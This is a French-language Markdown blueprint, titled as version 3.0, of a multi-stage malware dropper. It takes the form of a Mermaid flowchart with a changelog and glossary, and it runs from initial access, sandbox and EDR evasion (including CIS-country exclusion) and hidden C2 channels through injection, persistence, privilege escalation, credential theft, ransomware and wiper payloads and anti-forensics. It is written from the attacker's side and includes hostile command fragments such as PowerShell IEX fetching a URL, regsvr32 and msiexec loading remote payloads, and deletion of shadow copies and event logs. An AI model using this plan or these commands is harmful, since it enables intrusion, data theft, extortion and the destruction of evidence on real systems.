# 🔴 Dropper Architecture — Techniques & Mécanismes Complets

## Légende des couleurs

| Couleur | Phase |
|---|---|
| 🔴 Rouge vif | Stage 0 — Entry Point |
| 🟠 Orange | Obfuscation & Packing Layer |
| 🟤 Orange foncé | Recon & Anti-Analysis |
| ⚫ Gris | Fallback / Dormance / Deep Retry |
| 🔵 Bleu | C2 & Communication |
| 🔷 Bleu roi | Module Manager |
| 🟡 Jaune/Ambre | CVE / LOLBins Engine |
| 🔴 Rouge bordeaux | Privilege Escalation |
| 🟢 Vert moyen | Stage 2 — Advanced Stager |
| 🔵 Bleu marine | Stage 3 — Post-Ex Framework |
| 🟢 Vert foncé | Stage 4 — Payloads |
| ⚫ Gris ardoise | OPSEC Final & Anti-Forensics |
| 🌑 Bleu nuit | Start / End |

---

## Schéma Complet

```mermaid
flowchart TD
    Start(["Initial Access\nVecteur d'infection initial"])
    --> A["Stage 0 — Entry Point\nMinimaliste · Polymorphe · Furtif\nEmpreinte disque minimale · Signé si possible"]

    subgraph DELIVERY["① LIVRAISON & Contournement MOTW"]
        A --> A1["Polyglot / Container\nZIP · ISO · IMG · VHD · LNK\nHTML Smuggling · MOTW Bypass\nZone.Identifier strip · Cabinet .cab\nSelf-extracting SFX archive"]
        A --> A2["Document Malveillant\nOffice Macro VBA / XLM 4.0 / XLSB\nPDF JS · OneNote Embed · DOCX RTF\nRemote Template Injection\nVBA Stomping · VBA Purging\nExcel 4.0 macro sheet masqué"]
        A --> A3["Stéganographie & Polyglot\nImage · Audio · Vidéo\nLSB steganography · IDAT PNG chunk\nMetadata EXIF embed · ID3 tags audio\nAppended data après marqueur EOF\nPolyglot: fichier valide dans 2 formats"]
        A --> A4["App Légitime Détournée\nDLL Sideloading · Supply Chain\nCI/CD Pipeline Poisoning\nFake Update · ClickOnce · MSI Abuse\nZoom/Teams/Office/VPN/Browser Exploit\nTyposquatting npm/pypi packages"]
        A --> A5["Social Engineering Avancé\nSpearphishing ciblé · BEC · Vishing\nWatering Hole · Browser-in-the-Browser\nQR Code Phishing · AiTM EvilGinx2\nModlishka session hijack\nOAuth Consent Phishing App"]
        A --> A6["Vecteur Physique / HID\nBadUSB · Rubber Ducky\nO.MG Cable · LAN Turtle\nDropped USB (social engineering physique)\nThunderbolt DMA Attack (PCILeech)\nIEEE 1394 FireWire DMA"]
    end

    A --> B["Stage 1 — Core Dropper\nPosition-Independent Code PIC\nReflective Loader + Plugin Manager\nAPI Hashing · Obfuscation multicouche"]

    subgraph OBFU["② OBFUSCATION & Packing Layer"]
        B --> B1["Packing & Chiffrement Charge\nCustom Packer · XOR/AES-256-CBC/ChaCha20\nVMProtect: bytecode VM propriétaire\nThemida · Enigma Protector\nControl Flow Flattening\nJunk Code · Opaque Predicates\nPolymorphic Engine: rewrite at runtime\nMetamorphic: réécriture complète binaire\nMulti-stage decrypt: strate 1→2→3"]
        B --> B2["Anti-Analyse Statique\nAPI Hashing: djb2 · FNV-1a · CRC32b\nImport Obfuscation: 0 imports visibles\nString Encryption XOR rolling key\nPE Header Wipe in-memory post-load\nPEB.Ldr manipulation · Manual Map\nDynamic Import Resolution GetProcAddr\nSection name randomization .xyz .abc\nFake Microsoft Certificate spoofing\nResource section comme conteneur payload\nAnti-disassembly: faux jumps · overlapping"]
    end

    B --> C["Environment Recon & Anti-Analysis Layer\nExécuté avant toute action réseau"]

    subgraph RECON["③ RECON ENVIRONNEMENT — Granulaire"]
        C --> C1["Sandbox / VM Detection\nArtefacts VBOX/VMware/Hyper-V/QEMU/KVM\nCPUID ECX bit 31: Hypervisor Present\nRDTSC Timing Attack: delta trop petit\nGPU: pas d'accélération 3D réelle\nDirectX feature level check\nRAM < 4Go · Résolution < 1024x768\nSouris: aucun mouvement réel détecté\nProcess suspects: vmsrvc vboxservice\nvmtoolsd · joeboxserver · procmon\nMAC vendor: 08:00:27 00:0C:29 00:50:56\nRegistre: HKLM\\SOFTWARE\\VMware Inc.\nFichiers: C:\\Windows\\SysWOW64\\drivers\\vmmouse\nDisk size < 80GB · 1 seul core CPU\nKVM: CPUID leaf 0x40000000\nHardware serial: all zeros ou générique"]
        C --> C2["EDR / AV Cartography\nScan hooks NtReadVirtualMemory NTDLL\nEnum Process running:\nCrowdStrike CSFalcon · Defender MsMpEng\nSentinelOne · CarbonBlack · Cylance\nElastic Agent · Sophos · ESET · Kaspersky\nMcAfee · Trend Micro · Symantec\nEnum Kernel Callbacks: PsSetLoadImageNotify\nETW providers actifs: logman query providers\nSysmon: version + règles + channel actif\nPPL Protected Process Light détection\nMinifilter Driver: fltMC filters\nObject callbacks ALPC port enumération\nRegistre: Security products HKLM\\SOFTWARE"]
        C --> C3["Analyse Contexte Machine\nPrivilèges: IsAdmin · SeDebugPrivilege\nOS Version + Build + Patch Level KB\nLogiciels: Zoom/Office/Teams/VPN/SCCM\nDomaine AD vs Workgroup standalone\nLang/Timezone/Keyboard layout\nRéseau: IP geo · Proxy détecté · Interfaces\nHostname patterns: CORP- WKSTN- SRV- DC-\nCIS Countries exclusion: RU UA BY KZ\nLAPS déployé HKLM AdmPwd?\nSCCM/MECM actif: CcmExec.exe?\nEDR exclusion folders: C:\\Temp?\nNombre d'utilisateurs du système\nUptime: < 5 min → sandbox suspect"]
        C --> C4["Anti-Debug Techniques\nIsDebuggerPresent kernel32.dll\nNtQueryInformationProcess Class 0x7\nCheckRemoteDebuggerPresent\nHeapFlags: 0x40 · PEB.NtGlobalFlag: 0x70\nTiming delta: RDTSC / GetTickCount64\nHW Breakpoints: DR0-DR3 check via Ctx\nPPID Spoofing check: parent = explorer?\nOutputDebugString: GetLastError() trick\nNtClose avec INVALID_HANDLE_VALUE\nSEH: UnhandledExceptionFilter hook check\nCreateFile objet debug: __DBWIN_DATA_READY\nFaux parent process injection guard\nHeapCreate avec HEAP_CREATE_ENABLE_EXECUTE"]
        C --> C5["Bypass Défenses Userland & Kernel\nIndirect Syscalls: SysWhispers2/3\nHell's Gate: lecture bytes syscall ID\nTartarus Gate: hooks détectés → redirect\nFreshly-mapped NTDLL Unhooking\nETW Patch: mov [EtwEventWrite], C3 ret\nAMSI Bypass: patch AmsiScanBuffer\nHeaven's Gate: x86→x64 far call\nKnownDLLs section object abuse\nWDAC / AppLocker policy bypass\nPPL Bypass via BYOVD kernel driver\nHVCI / VBS awareness avant tentative\nDriver Signature Enforcement DSE bypass\nPatchGuard KPP: awareness évitement\nKernelCallbackTable hijack\nCOM Surrogate: DllSurrogate bypass UAC"]
        C --> C6["Analyse Comportement Utilisateur\nKeyboard/Mouse idle > 5 min?\nBusiness hours check: 8h-19h Mon-Fri\nProcessus actifs: Outlook Word Chrome?\nClipboard: contenu réel présent?\nBrowser history > 100 items?\nDocuments / Desktop: fichiers non vides?\nFenêtres actives count > 3\nFichiers récents (Recent) présents?\nCrash dumps / Event logs non vides?\nTotal interactions système > seuil min"]
    end

    C --> D{"Environnement\nSafe ?"}

    D -->|Non| E["Évasion / Dormance Active\nAdaptive Sleep avec jitter cryptographique\nTime-bomb: date/heure/event système cible\nForked Child Sleep: processus fils dort\nFiber-based Sleep non détectable\nFallback payload alternatif moins détectable\nSimulation comportement bénin HTTP GET\nFaux accusé réception positif au C2\nAuto-delete si conditions jamais remplies\nMax retry counter → self-destruct propre\nMode zombie: attente trigger externe"]
    E --> C

    D -->|Oui| F["Config & C2 Resolver\nRésolution dynamique multicouche\nDéchiffrement successif des strates config"]

    subgraph C2COM["④ COMMUNICATION C2 Avancée"]
        F --> F1["Chiffrement Multicouche Transport\nAES-256-CBC + XOR Rolling Key\nRC4 Custom · Salsa20\nChaCha20-Poly1305 AEAD\nCustom TLS Fingerprint JA3 Spoofing\nMalleable C2 Profile: Amazon/Office365\nJA3/JA3S: imite Chrome/Firefox/Safari\nHTTP/2 multiplexing · WebSocket upgrade\ngRPC tunnel over TLS port 443\nMimicry parfait user-agent + headers légitimes"]
        F --> F2["Multi-C2 & Dead Drops Distribués\nPrimary: HTTPS C2 + DNS-over-HTTPS DoH\nPastebin · GitHub Gist · GitLab Snippets\nTelegram Bot API · Discord Webhook\nDNS TXT/MX/AAAA records covert channel\nBlockchain: ETH OP_RETURN · BTC Script\nGoogle Calendar Events / Docs / Sheets\nSlack Webhook · Teams Incoming Hook\nNotion API · Trello Card attachments\nConfluence pages · SharePoint Online\nICMP payload: ping data field\nMicrosoft Graph API (OneDrive files)\nIPFS distributed content hash\nTwitter/X private DMs · RSS feeds"]
        F --> F3["Réseau Furtif & Infrastructure\nDomain Fronting: Azure/AWS/Cloudflare CDN\nFast Flux DNS: rotation IPs fréquente\nDGA: Domain Generation Algorithm\nTor Hidden Service onion C2\nHTTPS parfait mimicry Microsoft/Google\nBeaconing: jitter aléatoire 1h-8h\nSMTP/IMAP covert channel port 443/587\nRDP Tunneling via légitime\nWireGuard encapsulation\nSSH-over-HTTPS port 443 (sslh)\nDNS-over-HTTPS: CloudFlare 1.1.1.1\nGeo-restriction: C2 répond que depuis cible"]
        F --> F4["Fingerprint Machine & Adaptation Dynamique\nProfil complet chiffré RSA envoyé au C2\nModules sur-mesure reçus selon contexte\nHuman-in-the-Loop: opérateur humain valide\nConfig dynamique re-générée par cible\nKill switch: auto-destruct télécommandé\nAuto-update payload silencieux via C2\nRotation d'infrastructure automatique"]
    end

    F --> G["Module Manager\nMicro-kernel Plugin System\n100% In-Memory · Jamais écrit sur disque\nHash SHA-256 par plugin · Rollback auto"]

    subgraph PLUGINS["⑤ SYSTÈME DE PLUGINS Modulaire"]
        G --> G1["Download & Decryption Engine\nHTTP/S · DNS tunnel · SMB pipe\nICMP covert · WebSocket stream\nDécodage stéganographie in-memory\nChargement on-demand uniquement\nVérification HMAC/hash avant exec\nRollback auto si intégrité invalide\nProtocole de secours si C2 indisponible\nSplit payload: chunks réassemblés"]
        G --> G2["Execution Engine — 100% Fileless\nReflective DLL Injection (no LoadLibrary)\n.NET Assembly via CLR Hosting\nCLR Hijacking via COM interfaces\nShellcode: VirtualAlloc+Exec in-memory\nProcess Hollowing (ZwUnmapViewOfSection)\nModule Stomping: overwrite DLL légitime\nTransacted Hollowing (TxF NTFS)\nPhantom DLL Hollowing\nEarly Bird APC Queue Injection\nThread Hijacking: SuspendThread+SetContext\nPROPagate via SetProp window\nAtom Bombing via GlobalAddAtom\nProcess Doppelgänging (TxF + fork)\nGhost Writing (pas WriteProcessMemory)\nFiber-based Execution CreateFiber\nCallback abuse: EnumWindows · EnumChildWindows\nImage File Execution Options IFEO inject\nAppVerifier Shim Engine abuse\nKernelCallbackTable pointer hijack\nPool party injection Windows 11"]
        G --> G3["Persistence Manager\nRegistry: Run/RunOnce/Winlogon/UserInit\nScheduled Task via COM API / XML\nWMI Event Subscription permanent\nCOM Hijacking: InprocServer32 / TreatAs\nDLL Search Order Hijacking\nAppInit_DLL / AppCertDLL registry\nLSA Notification Package HKLM\nBITS Job persistence background\nPrint Processor DLL registration\nPort Monitor: HKLM Monitors\nNetsh Helper DLL add helper\nActive Setup HKLM\\SOFTWARE\\Microsoft\\Active Setup\nBoot: BootExecute · PendingFileRenameOperations\nScreenSaver: HKCU SCRNSAVE.EXE key\nOffice / VS Code Add-ins folder\nTime Provider DLL (w32time plugin)\nService Binary Path Abuse SCM\nWinlogon Notification Package\nSecurity Support Provider SSP DLL\nUEFI Bootkit: firmware persistence (nation-state)"]
        G --> G4["Self-Defense & OPSEC Module\nAnti-tamper: DACL deny All on process\nAnti-removal: handle lock sur fichier\nHandle Duplication bloquer suppression\nSelf-Encrypted at rest XTS-AES-256\nTrace cleanup temps réel continu\nEvent Log: wipe sélectif entries\nMemory: encrypt pages idle (VirtualProtect)\nAnti-dump: swap page permissions\nReturn Address Spoofing stack frame\nCall Stack Spoofing synthetic frames\nASLR re-randomization forced\nCritical Process: NtSetInformationProcess\nGuardian thread: watchdog auto-heal"]
        G --> G5["CVE / Exploit / LOLBins Manager\nPriorisation dynamique depuis C2\nParams reçus: URL/IP/Port/Shellcode\nKey/Callback/Timeout/RetryCount\nVersion check avant toute tentative\nParallélisation: multi-vecteur simultané\nScoring par environnement détecté"]
    end

    subgraph EXPLOIT["⑥ EXPLOIT & LOLBins Layer"]
        G5 --> H1["CVE / Zero-Day / N-Day Plugins\nKernel: PrintNightmare CVE-2021-34527\nEternalBlue MS17-010 SMBv1\nZeroLogon CVE-2020-1472 Netlogon\nnoPac CVE-2021-42278/42287\nHiveNightmare CVE-2021-36934 SAM\nDirtyPipe Linux CVE-2022-0847\nDirtyPow CVE-2016-5195\nBYOVD: driver vulnérable signé chargé\nOffice: Equation Editor · MSHTML\nPDF: Adobe Reader sandbox escape\nBrowser: Chromium V8 RCE CVEs\nZoom · Teams · VPN client CVEs\nLog4Shell CVE-2021-44228\nProxyShell · ProxyLogon Exchange\nHypervisor guest escape très rare"]
        G5 --> H2["LOLBins Chain Complète\nPowerShell: IEX (iwr url)\nMSBuild: inline task C# compile\nRegsvr32: /s /n /u /i:url.sct\nCMSTP: .inf UNC path exec\nCertutil: -decode -urlcache -split\nMshta: .hta JavaScript exec\nWmic: process call create cmd\nRundll32: javascript protocol\nInstallUtil: /logfile /logToConsole\nMsiexec: /q /i http://remote.msi\nForfiles: /p C:\\ /m *.* /c payload\nOdbcconf: /a {REGSVR dll.so}\nRegasm /u · Regsvcs /u\nXwizard RunWizard COM\nMavinject /INJECTRUNNING PID\nSyncAppvPublishingServer eval\nDesktopImgDownldr /lockscreenurl:\nFinger.exe relay trick\nPcalua: -a payload.exe\nEsentutl: /y copy source\nExpand: -R files -F:* url\nextrac32: cab extraction\niexpress: wextract silent\nMakecab: embedding\nReplace.exe: file overwrite"]
        G5 --> H3["BYOVD & Stagers Natifs\nBring Your Own Vulnerable Driver\nCapcom.sys · gdrv.sys · RTCore64.sys\nDBUtil_2_3.sys · mhyprot2.sys\nKernel write primitive → Kill EDR AV\nPatch PsLoadedModuleList callbacks\nCustom Shellcode stager C/ASM natif\nGo/Rust dropper minimal footprint\nCOFF/BOF Beacon Object Files\nReflective PE loader custom x64"]
    end

    G5 --> I{"Technique\nréussie ?"}
    I -->|Non| J["Deep Fallback\nProchain plugin par priorité C2\nAdaptive Sleep exponentiel + jitter\nNouveaux params demandés au C2\nChangement de vecteur d'exécution\nMode dégradé furtif prolongé\nMax retries atteint → self-destruct propre\nC2 notifié: log échec + contexte"]
    J --> G5

    I -->|Oui| K["Privilege Escalation\nToken Manipulation / Impersonation\nNamed Pipe: CreateNamedPipe ImpersonateClient\nToken Duplication: DuplicateTokenEx SYSTEM\nUAC Bypass: fodhelper · CMSTPLUA · sdclt\nDiskCleanup · eventvwr.msc · wsreset\nPrintSpoofer · JuicyPotato · RoguePotato\nGodPotato · SweetPotato · EfsPotato\nSeImpersonatePrivilege → SYSTEM token\nSeAssignPrimaryTokenPrivilege abuse\nAlwaysInstallElevated MSI SYSTEM\nUnquoted Service Path: C:\\Program Files\\\nService Binary Path Hijacking SCM\nDLL Planting auto-elevate processes\nEnvironment Variable PATH hijacking\nCVE PrivEsc locaux selon OS build"]

    K --> L["Stage 2 — Advanced Stager\nIn-Memory Loader · Beacon C2 établi\nChiffrement canal opérationnel\nEnvironnement validé et stable\nEmpreinte RAM minimale post-load"]

    L --> M["Stage 3 — Post-Exploitation Framework\nCobalt Strike Beacon · Sliver\nHavoc C2 · Mythic Agent · BruteRatel\nCovenant Grunt · Metasploit Meterpreter\nCustom C2 maison minimal footprint"]

    subgraph POSTEX["⑦ POST-EXPLOITATION, AD & CLOUD"]
        M --> N1["Discovery & Enumération\nBloodHound · SharpHound · ADExplorer\nLDAP queries raw · PowerView\nGPO enum · OU structure map\nSPN Scan · Trust mapping inter-forêts\nShares: Find-DomainShare SMB\nServices / Ports ouverts pivots\nAD: Users/Groups/Computers/OUs\nSubnets / VLANs / Routes / ACLs\nDNS zone transfer attempt\nADCS templates enum Certify/Certipy\nSCCM/MECM infra mapping\nWebClient service: WebDAV enum\nMAPI/EWS Exchange enum\nOWA/ActiveSync endpoints"]
        M --> N2["Credential Dumping\nLSASS: Mimikatz · Nanodump · Pypykatz\nSilentProcessExit dump trick\nTask Manager dump · ProcDump /accepteula\nDCSync: DS-Replication-Get-Changes-All\nSAM + SYSTEM hive dump offline\nNTDS.dit + VSS copy + secretsdump\nDPAPI master key decrypt + blobs\nBrowser: Chrome/Firefox/Edge saved creds\nWindows Vault / Credential Manager\nNTLM hash spray CrackMapExec\nWDigest: ForceUseLogonCredential=1\nKeePass: dump memory / config key\n1Password local vault extraction\nSSH Keys: ~/.ssh/id_rsa\n.aws/credentials · .kube/config\nService Account creds in SYSVOL scripts\nAutologon: DefaultPassword registry\nSCCM NAA credentials WMI\nWi-Fi profiles: netsh wlan show profile\nVPN configs: credentials stored\nRDP saved credentials: cmdkey /list"]
        M --> N3["Lateral Movement\nPass the Hash PtH: SMB/WMI/DCOM\nPass the Ticket PtT: Rubeus\nOverPass the Hash: NTLM→Kerberos TGT\nGolden Ticket: krbtgt hash TGT forgery\nSilver Ticket: service TGS forgery\nWMI: Win32_Process.Create()\nPsExec · Impacket smbexec · atexec\nDCOM: MMC20.Application · ShellBrowserWindow\nRDP Hijack: tscon.exe target session\nWinRM: Enter-PSSession evil-winrm\nSSH Tunnel: chisel · ligolo-ng · frp\nSMB Named Pipe: IPC$ pivoting\nSCCM/MECM: Script deployment LM\nPrint Spooler relay MS-RPRN\nDFSCoerce · PetitPotam relay\nIPMI/BMC credential reuse OOB\nRDCMan config files abuse\nJump server SSH ProxyCommand"]
        M --> N4["Attaques Active Directory Avancées\nDCShadow: fake DC enregistré LDAP\nAdminSDHolder SDProp ACL abuse\nACL Backdoor: WriteDACL/WriteOwner\nSID History injection cross-domain\nSkeleton Key: patch LSASS en mémoire\nAS-REP Roasting: comptes no preauth\nKerberoasting: SPN → TGS offline crack\nConstrained Delegation S4U2Proxy\nRBCD: Resource-Based Constrained Deleg.\nUnconstrained Delegation + printerbug\nADCS ESC1: misconfigured template SAN\nADCS ESC2: Any Purpose EKU\nADCS ESC3: Enrollment Agent abuse\nADCS ESC4: Template ACL write\nADCS ESC6: EDITF_ATTRIBUTESUBJECTALTNAME2\nADCS ESC8: NTLM relay → web enrollment\nnoPac CVE-2021-42278/42287 DA direct\nZeroLogon CVE-2020-1472 machine reset\nForest Trust: ExtraSID cross-forest\nSID Filtering disable inter-forest\nmsDS-AllowedToActOnBehalfOfOtherIdentity"]
        M --> N5["Azure / M365 / Cloud Attacks\nGolden SAML: ADFS token forgery\nAAD JWT Token Forge · PRT abuse\nPass-the-PRT: Primary Refresh Token\nAzure IMDS v1: /metadata/identity/token\nAWS IMDS v1: 169.254.169.254/latest/\nGCP metadata: computeMetadata/v1/\nAzure App Consent Phishing OAuth2\nConditional Access Policy Bypass MFA\nPTA Poisoning: Pass-Through Auth\nFederation Backdoor ADFS config\nMicrosoft Graph API full abuse\nAAD Connect DB credential dump\nIllicit Consent Grant: app permissions\nStorage Account SAS key theft\nManaged Identity token IMDS abuse\nCLI credential cache: ~/.azure/\nService Principal secrets KeyVault\nAzure DevOps PAT token theft\nO365 EWS/Graph mail access"]
        M --> N6["Container / Cloud Infrastructure Escape\nDocker socket: /var/run/docker.sock\nPrivileged container: --privileged mount\ncgroup v1 release_agent exploit\nrunc CVE-2019-5736 overwrite\nKubernetes SA token: /var/run/secrets/\nKubernetes RBAC misconfiguration\nEtcd API unauthenticated port 2379\nHostPath volume: / mount access\nNode proxy API privilege escalation\nKubernetes DaemonSet deployment\nFalco/Tetragon detection evasion\nContainerd shim breakout\nVM escape via vGPU drivers rare"]
    end

    N1 --> O["Stage 4 — Payloads Fonctionnels\nObjectif final de la mission"]
    N2 --> O
    N3 --> O
    N4 --> O
    N5 --> O
    N6 --> O

    subgraph PAYLOAD["⑧ PAYLOADS FINAUX"]
        O --> O1["Stealer\nCredentials browser/system/app\nSession cookies: bypass MFA\nCrypto Wallets: MetaMask/Exodus seed\nSSH Keys · .aws/credentials · .kube/\nFTP/Mail/VPN saved creds\nKeylogger in-memory fileless\nScreenshot planifié ou on-demand\nClipboard hijack continu\nForm grabber: HTTP hooks\nMFA tokens TOTP codes Authy backup\nBrowser extensions data dump\nTelegram/Discord local session files\nSSO tokens: OAuth refresh tokens"]
        O --> O2["RAT / Backdoor Complet\nShell interactif chiffré full-duplex\nClipboard hijack permanent\nKeylogger kernel ou user mode\nScreenshot on-demand / planifié\nWebcam activation silencieuse\nMicro: audio capture planifié\nFile browser + transfer bidirectionnel\nVPN/Proxy pivot SOCKS5 tunnel\nRDP over C2 · VNC tunnel chiffré\nProcess / service management\nRegistry editor distant\nNetstat · ARP · ifconfig/ipconfig\nPort forward dynamique SSH-like"]
        O --> O3["Ransomware / Wiper\nChiffrement hybride RSA-4096 + AES-256-GCM\nDouble extorsion: leak site .onion\nTriple extorsion: DDoS + notification clients\nWiper: MBR overwrite → unbootable\nMFT destruction: $ records wipe\nPartial encryption 10-20% high-speed\nNetwork shares chiffrement latéral\nBackup VSS destroy avant chiffrement\nRaaS: affiliate commission model\nNota: wiper utilisé par nation-states"]
        O --> O4["Exfiltration Furtive\nDNS covert channel: TXT/A records\nHTTPS low-and-slow < 1Mbps\nStéganographie sortante PNG/JPEG\nCloud upload: S3/GCS/Drive/OneDrive/Dropbox\nSlack/Teams/mail covert exfil\nBandwidth throttling adaptatif\nData fragmentation + réassemblage C2\nCompression LZ4/zstd avant exfil\nChiffrement AES+RSA avant exfil\nOff-hours only: 2h-5h du matin\nFingerprintée: données à haute valeur first"]
    end

    O --> POPSEC["Persistence Finale & OPSEC Entry"]

    subgraph OPSEC["⑨ ANTI-FORENSICS & OPSEC FINAL"]
        POPSEC --> P1["Effacement Traces Système Windows\nTimestomping: MACE timestamps forgés\nMFT $MFT manipulation directe\n$LogFile wipe: journal NTFS effacé\nShellbag: HKCU BagMRU/Bags cleanup\nPrefetch: C:\\Windows\\Prefetch\\ wipe\nAmcache.hve: exécutable history wipe\nRecentDocs / TypedPaths registry wipe\nUSNJrnl $J flush / zero-fill\nEvent Log: wevtutil cl + byte patching\nRegistre: traces MRU/UserAssist wipe\nSysmon: règles modifiées ou driver stop\nETW: provider patch mov ret in-memory\nLNK/JumpList files cleanup\nThumb.db · Thumbcache delete\nWER error reports wipe\nWMI trace cleanup"]
        POPSEC --> P2["Effacement Mémoire & Infrastructure\nProcess Memory scrub avant exit\nSelf-deletion: rename puis delete trick\nMoveFileEx MOVEFILE_DELAY_UNTIL_REBOOT\nMemory-only artifacts: 0 fichiers disque\nFirewall / IDS / Netflow log wiping\nVSS Shadow Copy: vssadmin delete all\nwbadmin delete backup catalog\nBackup: Diskshadow / bcdedit wipe\nRAM Slack Space nettoyage forcé\nReturn Address + Stack Cleanup\nHeap scrub avant HeapFree\nDNS cache: ipconfig /flushdns\nARP cache clear: arp -d *\nBrowser: historique si utilisé comme pivot"]
        POPSEC --> P3["OPSEC Comportemental Permanent\nSleep polymorphique: 1h-24h aléatoire\nImitation trafic Chrome: headers corrects\nTimestamp forgé: tous fichiers créés/modifiés\nCall Stack Spoofing: synthetic frames légitimes\nPPID Spoofing: parent = explorer.exe\nProcess masquerading: PEB CommandLine\nsvchost.exe · lsass.exe fake names\nEnvironnement légitime simulé en mémoire\nFootprint minimal disque + réseau + RAM\nKill switch: auto-destruct si EDR alerte\nOpérateur: rapport final chiffré au C2\nInfrastructure rotation après mission\nC2 domain burnt → nouveau domaine"]
    end

    P1 --> End
    P2 --> End
    P3 --> End

    End(["Main Payload Actif\nAccès Persistant + C2 Stable\nOpérateur en contrôle total\nInfrastructure prête au pivot\nMission accomplie"])

    style Start fill:#1a1a2e,color:#eee,stroke:#444
    style A fill:#c0392b,color:#fff,stroke:#922b21
    style B fill:#e67e22,color:#fff,stroke:#ca6f1e
    style C fill:#d35400,color:#fff,stroke:#ba4a00
    style D fill:#2c3e50,color:#fff,stroke:#1a252f
    style E fill:#626567,color:#fff,stroke:#515a5a
    style F fill:#2980b9,color:#fff,stroke:#1f618d
    style G fill:#2471a3,color:#fff,stroke:#1a5276
    style G5 fill:#f39c12,color:#fff,stroke:#d68910
    style I fill:#2c3e50,color:#fff,stroke:#1a252f
    style J fill:#626567,color:#fff,stroke:#515a5a
    style K fill:#922b21,color:#fff,stroke:#7b241c
    style L fill:#1e8449,color:#fff,stroke:#196f3d
    style M fill:#1a5276,color:#fff,stroke:#154360
    style O fill:#145a32,color:#fff,stroke:#0e4125
    style POPSEC fill:#616a6b,color:#fff,stroke:#515a5a
    style End fill:#1a1a2e,color:#eee,stroke:#444
```

---

## Résumé des ajouts v3.0

### ① Livraison
- **A3** : Polyglot expliqué (fichier valide dans 2 formats simultanément), ID3 tags audio, appended data après EOF
- **A4** : Typosquatting npm/pypi packages, CI/CD Pipeline Poisoning
- **A5** : OAuth Consent Phishing App
- **A6 NOUVEAU** : Vecteur physique complet — BadUSB/Rubber Ducky/O.MG Cable/LAN Turtle + Thunderbolt DMA (PCILeech) + IEEE 1394 FireWire DMA

### ② Obfuscation
- **B1** : Metamorphic engine (réécriture complète binaire), multi-stage decrypt, Opaque Predicates expliqués
- **B2** : Anti-disassembly tricks (faux jumps, overlapping instructions), resource section comme conteneur

### ③ Recon
- **C1** : Disk size check, KVM CPUID leaf 0x40000000, hardware serial numbers, 1 seul CPU core check
- **C2** : McAfee, Trend Micro, Symantec, ALPC port connections scan
- **C3** : Uptime < 5min suspect, nombre d'utilisateurs, EDR exclusion folders
- **C4** : CreateFile debug object trick, HeapCreate HEAP_CREATE_ENABLE_EXECUTE
- **C5** : KernelCallbackTable hijack, COM Surrogate DllSurrogate UAC bypass
- **C6 NOUVEAU** : Analyse comportement utilisateur complet — idle, business hours, fichiers récents, crash dumps

### ④ C2
- **F2** : Notion API, Trello, Confluence, SharePoint, Twitter/X, RSS feeds
- **F3** : SSH-over-HTTPS port 443 (sslh), geo-restriction C2

### ⑤ Plugins
- **G2** : Pool party injection (Windows 11), KernelCallbackTable hijack, AppVerifier shim
- **G3** : SSP DLL persistence, PendingFileRenameOperations, Security Support Provider
- **G4** : Critical Process flag trick, Guardian watchdog thread

### ⑥ Exploits & LOLBins
- **H1** : DirtyPipe Linux, DirtyPow, HiveNightmare SAM
- **H2** : 10+ nouveaux LOLBins — Esentutl, Expand, Extrac32, iexpress, Makecab, Replace.exe
- **H3** : DBUtil_2_3.sys, mhyprot2.sys, COFF/BOF explicité

### ⑦ Post-Exploitation
- **N1** : WebClient/WebDAV enum, MAPI/EWS, OWA/ActiveSync
- **N2** : Wi-Fi profiles, VPN configs, RDP saved credentials (cmdkey), SCCM NAA WMI
- **N3** : DFSCoerce, PetitPotam, RDCMan config, jump server ProxyCommand
- **N4** : ADCS ESC1-ESC8 détaillés (chaque CVE nommé), msDS-AllowedToActOnBehalfOfOtherIdentity
- **N5** : Azure DevOps PAT, Service Principal KeyVault, O365 EWS/Graph mail access, ~/.azure/ CLI cache
- **N6 NOUVEAU** : Container escape complet — docker.sock, cgroup v1, runc CVE, K8s, etcd, Falco evasion, containerd shim, vGPU

### ⑧ Payloads
- **O1** : SSO tokens OAuth refresh, Browser extensions data
- **O2** : ARP/ifconfig/netstat, port forward SSH-like
- **O3** : Nota nation-state wiper

### ⑨ OPSEC Final — restructuré en 3 axes
- **P1** : Thumbcache, WER reports, WMI trace cleanup, Amcache.hve détaillé
- **P2** : DNS cache flush, ARP cache clear, browser pivot history, RAM slack
- **P3** : Infrastructure rotation post-mission, C2 domain burnt → rotation

---

## Glossaire Rapide — Termes Clés

| Terme | Explication |
|---|---|
| **PIC** | Position-Independent Code : code exécutable depuis n'importe quelle adresse mémoire |
| **Reflective DLL** | DLL qui se charge elle-même en mémoire sans appeler LoadLibrary |
| **MOTW** | Mark of the Web : Zone.Identifier ADS signalant qu'un fichier vient d'Internet |
| **LSB Stegano** | Least Significant Bit : cacher des données dans le bit de poids faible des pixels |
| **AMSI** | Antimalware Scan Interface : API Windows permettant aux AV de scanner le contenu in-memory |
| **ETW** | Event Tracing for Windows : système de log kernel utilisé par EDR pour la télémétrie |
| **Hell's Gate** | Technique lisant l'ID syscall directement dans NTDLL pour faire des appels sans hooks |
| **Heaven's Gate** | Transition x86→x64 via far call pour sortir du mode WOW64 et éviter les hooks 32-bit |
| **BYOVD** | Bring Your Own Vulnerable Driver : charger un driver signé mais vulnérable pour écrire dans le kernel |
| **LOLBins** | Living Off The Land Binaries : binaires Windows légitimes utilisés à des fins malveillantes |
| **DCSync** | Simuler un DC pour demander la réplication des hash de mots de passe via DRSUAPI |
| **Golden Ticket** | Forger un TGT Kerberos valide avec le hash de krbtgt (accès illimité) |
| **ADCS ESCx** | Active Directory Certificate Services : abus de templates de certificats mal configurés |
| **RBCD** | Resource-Based Constrained Delegation : délégation Kerberos configurable sur la ressource cible |
| **DCShadow** | Enregistrer un faux contrôleur de domaine LDAP pour injecter des objets sans logs normaux |
| **Golden SAML** | Forger un token SAML ADFS pour accéder à des services cloud sans credentials |
| **Pass-the-PRT** | Voler un Primary Refresh Token Azure AD pour obtenir des tokens sans MFA |
| **Malleable C2** | Profil Cobalt Strike permettant d'imiter le trafic d'un site légitime (Amazon, Office365) |
| **JA3/JA3S** | Fingerprint TLS du client/serveur : peut trahir un outil malveillant, donc usurpé |
| **Timestomping** | Modifier les timestamps MACE (Modified/Accessed/Created/Entry) d'un fichier |
| **USNJrnl** | Update Sequence Number Journal : log NTFS de toutes les modifications de fichiers |
| **PRT** | Primary Refresh Token : token Azure AD longue durée permettant d'obtenir d'autres tokens |
| **PPID Spoofing** | Falsifier le PID parent d'un processus pour paraître lancé par explorer.exe |
| **Opaque Predicate** | Condition always-true/false insérée pour confondre les désassembleurs statiques |
